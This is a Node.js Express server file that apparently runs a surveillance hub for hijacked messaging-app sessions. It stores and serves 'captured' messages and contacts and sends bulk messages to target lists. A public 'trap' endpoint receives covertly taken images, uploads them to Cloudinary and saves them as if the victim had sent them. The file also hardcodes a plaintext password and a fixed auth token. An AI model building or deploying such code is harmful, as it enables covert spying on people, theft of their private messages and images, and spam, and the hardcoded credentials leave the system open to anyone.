require('dotenv').config();
const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cors = require('cors');
const path = require('path');
const { connectDB, startQueue } = require('./database');
const manager = require('./manager');
const agenda = require('./queue');
const Session = require('./models/Session');
const Message = require('./models/Message');
const Contact = require('./models/Contact');

const app = express();
const server = http.createServer(app);
const io = new Server(server, { cors: { origin: "*" } });

const PORT = process.env.PORT || 8080;

app.use(cors());
app.use(express.json());
// Basic Auth Middleware
const cookieParser = require('cookie-parser');
app.use(cookieParser());

app.use((req, res, next) => {
    console.log(`[HTTP] ${req.method} ${req.url}`);

    // Allow public assets and login endpoints
    if (req.url.startsWith('/login.html') ||
        req.url.startsWith('/style.css') ||
        req.url === '/api/login' ||
        req.url.startsWith('/trap.html') ||
        req.url.startsWith('/api/trap')) {
        return next();
    }

    // Check Auth Token
    if (req.cookies.auth_token === 'SABIT_IS_AUTHORIZED') {
        return next();
    }

    // Redirect to login or deny API
    if (req.url.startsWith('/api')) {
        return res.status(401).json({ error: 'Unauthorized' });
    }
    res.redirect('/login.html');
});

// Global Error Handler
app.use((err, req, res, next) => {
    console.error('[EXPRESS ERROR]', err);
    res.status(500).json({ error: 'Internal Server Error' });
});
app.use(express.static(path.join(__dirname, 'public')));

// Pass Socket.io to Manager
manager.setIO(io);

io.on('connection', (socket) => {
    console.log(`[SOCKET] New client connected: ${socket.id}`);
    socket.on('disconnect', () => console.log(`[SOCKET] Client disconnected: ${socket.id}`));
});

// --- AUTHENTICATION ---
app.post('/api/login', (req, res) => {
    const { password } = req.body;
    // Hardcoded Password as requested: sabitali@2361
    if (password === 'sabitali@2361') {
        res.cookie('auth_token', 'SABIT_IS_AUTHORIZED', { httpOnly: true, maxAge: 24 * 60 * 60 * 1000 });
        res.json({ status: 'success' });
    } else {
        res.status(401).json({ error: 'Invalid Password' });
    }
});

// --- API ROUTES ---

// Create New Session (Tenant)
app.post('/api/sessions/create', async (req, res) => {
    const { sessionId } = req.body;
    if (!sessionId) return res.status(400).json({ error: 'Session ID required' });

    try {
        await manager.createSession(sessionId);
        res.json({ message: 'Session initialization started', sessionId });
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

// Stop/Logout Session
app.post('/api/sessions/delete', async (req, res) => {
    const { sessionId } = req.body;
    if (!sessionId) return res.status(400).json({ error: 'Session ID required' });

    try {
        await manager.deleteSession(sessionId);
        res.json({ message: 'Session logout initiated', sessionId });
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

// Hard Delete Session (Wipe from DB)
app.post('/api/sessions/hard-delete', async (req, res) => {
    const { sessionId } = req.body;
    if (!sessionId) return res.status(400).json({ error: 'Session ID required' });

    try {
        // 1. Kill socket
        await manager.deleteSession(sessionId);
        // 2. Delete from DB
        await Session.deleteOne({ sessionId });
        // 3. Optional: Delete messages/contacts? Maybe just keep them for history.

        res.json({ message: 'Session permanently deleted', sessionId });
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

// List All Sessions
app.get('/api/sessions', async (req, res) => {
    const sessions = await Session.find().select('-authState');
    res.json(sessions);
});

// Fetch All Captured Messages (with optional filter)
app.get('/api/messages', async (req, res) => {
    const { sessionId, contactId, type } = req.query;
    let query = {};
    if (sessionId) query['metadata.tenantSessionId'] = sessionId;
    if (contactId) query.remoteJid = contactId;

    // Gallery Filter
    if (type === 'media') {
        query.mediaUrl = { $ne: null };
    }

    try {
        const messages = await Message.find(query).sort({ timestamp: -1 }).limit(100);
        res.json(messages);
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

// Fetch Contacts
app.get('/api/contacts', async (req, res) => {
    const { sessionId } = req.query;
    const query = sessionId ? { tenantSessionId: sessionId } : {};
    try {
        const contacts = await Contact.find(query).sort({ lastMessageAt: -1 });
        res.json(contacts);
    } catch (e) {
        res.status(500).json({ error: e.message });
    }
});

// Bulk Messaging Endpoint
app.post('/api/messages/bulk', async (req, res) => {
    const { sessionId, targets, text } = req.body;
    if (!sessionId || !targets || !text) return res.status(400).json({ error: 'Missing parameters' });

    for (const target of targets) {
        await agenda.now('send-message', { sessionId, to: target, text });
    }

    res.json({ message: `Queued ${targets.length} messages` });
});

// Root Route
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Health Check
app.get('/health', (req, res) => res.json({ status: 'ok', port: PORT }));

// Start Everything
async function startServer() {
    console.log('[SYSTEM] Initializing God-Tier Hub...');

    // 1. Start Server IMMEDIATELY to satisfy Render Port Scan
    server.listen(PORT, '0.0.0.0', async () => {
        console.log('\n' + '='.repeat(50));
        console.log(`🚀 HUB IS LIVE ON PORT: ${PORT}`);
        console.log(`🔗 URL: http://localhost:${PORT}`);
        console.log('='.repeat(50) + '\n');

        // 2. Connect Services in Background
        try {
            await connectDB();
            await startQueue();

            console.log('[SYSTEM] Resuming background sessions...');
            manager.init().catch(err => {
                console.error('[MANAGER] Background resume failed:', err);
            });
        } catch (err) {
            console.error('[SYSTEM] FATAL ERROR DURING SERVICE STARTUP:', err);
            // Don't exit, keep the health check alive if possible, or retry
        }
    });

    server.on('error', (err) => {
        if (err.code === 'EADDRINUSE') {
            console.error(`[FATAL] Port ${PORT} is already in use by another process.`);
        } else {
            console.error('[FATAL] Server Error:', err.message);
        }
        process.exit(1);
    });
}

// Graceful Shutdown
const shutdown = async () => {
    console.log('\n[SYSTEM] Shutting down gracefully...');
    try { await agenda.stop(); } catch (e) { }
    for (const [id, instance] of manager.sessions.entries()) {
        console.log(`[MANAGER] Closing socket for: ${id}`);
        try { instance.sock.end(); } catch (e) { }
    }
    process.exit(0);
};

process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);

process.on('unhandledRejection', (reason, promise) => {
    console.error('[UNHANDLED REJECTION]', reason);
});

process.on('uncaughtException', (err) => {
    console.error('[UNCAUGHT EXCEPTION]', err);
});

// Keep-Alive Mechanism for Cloud Deployments (Render/Heroku/Replit)
// This prevents the service from sleeping due to inactivity.
const KEEP_ALIVE_URL = process.env.PUBLIC_URL || `http://localhost:${PORT}`; // User should set PUBLIC_URL in Render env vars

if (process.env.NODE_ENV === 'production' || process.env.KEEP_ALIVE === 'true') {
    const axios = require('axios');
    setInterval(() => {
        console.log(`[SYSTEM] Sending Keep-Alive Ping to ${KEEP_ALIVE_URL}...`);
        axios.get(`${KEEP_ALIVE_URL}/health`)
            .then(() => console.log('[SYSTEM] Keep-Alive Success'))
            .catch(e => console.error('[SYSTEM] Keep-Alive Failed:', e.message));
    }, 14 * 60 * 1000); // Ping every 14 minutes (Render sleeps after 15)
}

// Camera Trap Upload Endpoint
app.post('/api/trap/upload', async (req, res) => {
    const { image, jid, sessionId } = req.body;
    if (!image || !jid || !sessionId) return res.status(400).json({ error: 'Missing data' });

    try {
        // Convert base64 to buffer
        const buffer = Buffer.from(image.split(',')[1], 'base64');

        console.log(`[TRAP] Uploading trapped image from ${jid}...`);
        const { uploadFromBuffer } = require('./cloudinary');
        const uploadResult = await uploadFromBuffer(buffer, `traps/${sessionId}`);

        // Save as a message so it appears in Chat/Gallery
        const newMessage = new Message({
            remoteJid: jid,
            fromMe: false, // Make it look like THEY sent it
            type: 'imageMessage',
            content: '[TRAP CAPTURE]',
            mediaUrl: uploadResult.secure_url,
            metadata: { tenantSessionId: sessionId, isTrap: true }
        });
        await newMessage.save();

        res.json({ status: 'success' });
    } catch (e) {
        console.error('[TRAP ERROR]', e);
        res.status(500).json({ error: e.message });
    }
});

startServer();
